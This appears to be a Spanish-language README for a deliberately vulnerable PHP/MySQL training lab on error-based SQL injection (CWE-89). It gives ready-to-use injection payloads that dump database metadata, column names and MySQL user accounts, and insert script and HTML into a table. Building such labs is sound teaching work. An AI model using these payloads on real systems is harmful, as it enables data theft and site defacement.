# CWE-89 #

SQLi basado en errores es una técnica de inyección SQL que se basa en mensajes de error emitidos por el servidor de la base de datos para obtener información sobre la estructura de la base de datos. En algunos casos, la inyección SQL basada en errores por sí sola es suficiente para que un atacante enumere una base de datos completa

Si bien los errores son muy útiles durante la fase de desarrollo de una aplicación web, deben desactivarse en un sitio activo o registrarse en un archivo con acceso restringido.

## Requisitos ##

* PHP 8.3.10
* MySQL Server 8

## Ejecutando la vulnerabilidad ##

Levante el servidor:

```bash
php --S localhost:3000
```

Elija uno de los fabricantes, pruebe los siguientes payloads:

```sql
# Ver datos de la BD
id=-1 union select 1,database(),current_user(),version()--

# Observar los nombres de las columnas de la tabla producto
id=-1 union select 1,2,group_concat(column_name),4 from information_schema.columns where table_name='producto'--

# Ver los usuarios del servidor MySQL (solo funciona si el usuario es root)
id=-1 union select user,host,3,4 from mysql.user --

# Inyectar un script
id=1; insert into fabricante(id, nombre) values (12, '<script>alert("hackeado");</script>') --

# Inyectar HTML para mostrar una imagen desde la BD
id=1; insert into fabricante(id, nombre) values (13, '<img src="https://i.imgur.com/nnlcGK5.png" style="position: fixed; top: 10px; left: 10px;"> --
```
